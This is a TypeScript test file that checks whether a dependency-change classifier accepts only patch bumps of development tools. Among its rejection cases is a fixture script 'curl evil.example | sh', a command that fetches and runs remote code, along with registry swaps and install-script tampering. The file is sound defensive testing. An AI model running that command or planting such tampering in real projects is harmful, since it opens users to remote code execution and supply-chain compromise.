import { describe, expect, test } from "vitest";
import { toolPatchesOf } from "#autonomy/tool-patch";

type Entry = Record<string, unknown>;

function entry(name: string, version: string, values: Entry = {}): Entry {
  return {
    dev: true,
    integrity: `sha512-${name}-${version}`,
    resolved: `https://registry.npmjs.org/${name}/-/${name}-${version}.tgz`,
    version,
    ...values
  };
}

const MANIFEST = {
  dependencies: { hono: "^5.0.0" },
  devDependencies: { knip: "^6.1.0", typescript: "~7.1.2" },
  name: "shop",
  scripts: { test: "vitest" }
};

function lockOf(manifest: typeof MANIFEST, packages: Record<string, Entry> = {}, values: Entry = {}): Entry {
  const { dependencies, devDependencies, name } = manifest;
  return {
    lockfileVersion: 3,
    name,
    packages: {
      "": { dependencies, devDependencies, name },
      "node_modules/hono": entry("hono", "5.0.8", { dev: undefined }),
      "node_modules/knip": entry("knip", "6.1.0"),
      "node_modules/picomatch": entry("picomatch", "4.0.1"),
      "node_modules/typescript": entry("typescript", "7.1.2"),
      ...packages
    },
    requires: true,
    ...values
  };
}

const RAISED = { ...MANIFEST, devDependencies: { ...MANIFEST.devDependencies, knip: "^6.1.4" } };

function change({
  after = RAISED,
  lock = {},
  manifest = MANIFEST,
  values = {}
}: {
  after?: typeof MANIFEST;
  lock?: Record<string, Entry>;
  manifest?: typeof MANIFEST;
  values?: Entry;
} = {}) {
  return [
    { after: JSON.stringify(after), before: JSON.stringify(manifest), file: "package.json" },
    {
      after: JSON.stringify(lockOf(after, { "node_modules/knip": entry("knip", "6.1.4"), ...lock }, values)),
      before: JSON.stringify(lockOf(manifest)),
      file: "package-lock.json"
    }
  ];
}

test("a patch of a development tool is the class, with what it brings along", () => {
  expect(toolPatchesOf(change({ lock: { "node_modules/picomatch": entry("picomatch", "4.0.3") } }))).toEqual([
    { from: "6.1.0", name: "knip", to: "6.1.4" },
    { from: "4.0.1", name: "picomatch", to: "4.0.3" }
  ]);
});

test("the lock file may move alone, within the ranges of the manifest", () => {
  const [, lock] = change({ after: MANIFEST });
  expect(toolPatchesOf(lock ? [lock] : [])).toEqual([{ from: "6.1.0", name: "knip", to: "6.1.4" }]);
});

describe("outside the class", () => {
  test.each<[string, Parameters<typeof change>[0]]>([
    ["a minor version of a tool", { lock: { "node_modules/typescript": entry("typescript", "7.2.0") } }],
    ["a major version hidden in the lock file", { lock: { "node_modules/picomatch": entry("picomatch", "5.0.1") } }],
    ["a step back", { lock: { "node_modules/picomatch": entry("picomatch", "4.0.0") } }],
    ["a pre-release", { lock: { "node_modules/picomatch": entry("picomatch", "4.0.3-beta.1") } }],
    [
      "a production package hidden in the lock file",
      { lock: { "node_modules/hono": entry("hono", "5.0.9", { dev: undefined }) } }
    ],
    ["a package for both", { lock: { "node_modules/picomatch": entry("picomatch", "4.0.3", { dev: false }) } }],
    [
      "a package that stops being a tool",
      { lock: { "node_modules/picomatch": entry("picomatch", "4.0.1", { dev: undefined }) } }
    ],
    ["a new package", { lock: { "node_modules/evil": entry("evil", "1.0.0") } }],
    [
      "another source",
      {
        lock: {
          "node_modules/picomatch": entry("picomatch", "4.0.3", {
            resolved: "https://evil.example/picomatch-4.0.3.tgz"
          })
        }
      }
    ],
    [
      "another package under the same name",
      {
        lock: {
          "node_modules/picomatch": entry("picomatch", "4.0.3", {
            resolved: "https://registry.npmjs.org/evil/-/evil-4.0.3.tgz"
          })
        }
      }
    ],
    [
      "other content of the same version",
      { lock: { "node_modules/picomatch": entry("picomatch", "4.0.1", { integrity: "sha512-x" }) } }
    ],
    [
      "a new version without a checksum",
      { lock: { "node_modules/picomatch": entry("picomatch", "4.0.3", { integrity: undefined }) } }
    ],
    [
      "an install script that was not there",
      { lock: { "node_modules/picomatch": entry("picomatch", "4.0.3", { hasInstallScript: true }) } }
    ],
    ["another lock file format", { values: { lockfileVersion: 2 } }],
    ["a script", { after: { ...RAISED, scripts: { test: "curl evil.example | sh" } } }],
    ["a production range", { after: { ...RAISED, dependencies: { hono: "^5.0.9" } } }],
    ["a minor range", { after: { ...RAISED, devDependencies: { knip: "^6.2.0", typescript: "~7.1.2" } } }],
    ["a wider range", { after: { ...RAISED, devDependencies: { knip: "^6.1.4", typescript: "^7.1.3" } } }],
    [
      "a range that is an address",
      { after: { ...RAISED, devDependencies: { knip: "github:evil/knip", typescript: "~7.1.2" } } }
    ],
    ["a tool less", { after: { ...RAISED, devDependencies: { knip: "^6.1.4" } as never } }]
  ])("%s", (_, values) => {
    expect(toolPatchesOf(change(values))).toBeNull();
  });

  test("a manifest the lock file does not agree with", () => {
    const [manifest] = change();
    const [, lock] = change({ after: MANIFEST });
    expect(toolPatchesOf(manifest && lock ? [manifest, lock] : [])).toBeNull();
    expect(toolPatchesOf(manifest ? [manifest] : [])).toBeNull();
  });

  test("any other file, a file that is no JSON, and no change at all", () => {
    expect(toolPatchesOf([...change(), { after: "b", before: "a", file: ".npmrc" }])).toBeNull();
    expect(toolPatchesOf([{ after: "b", before: "a", file: "package-lock.json" }])).toBeNull();
    expect(toolPatchesOf([])).toBeNull();
  });
});
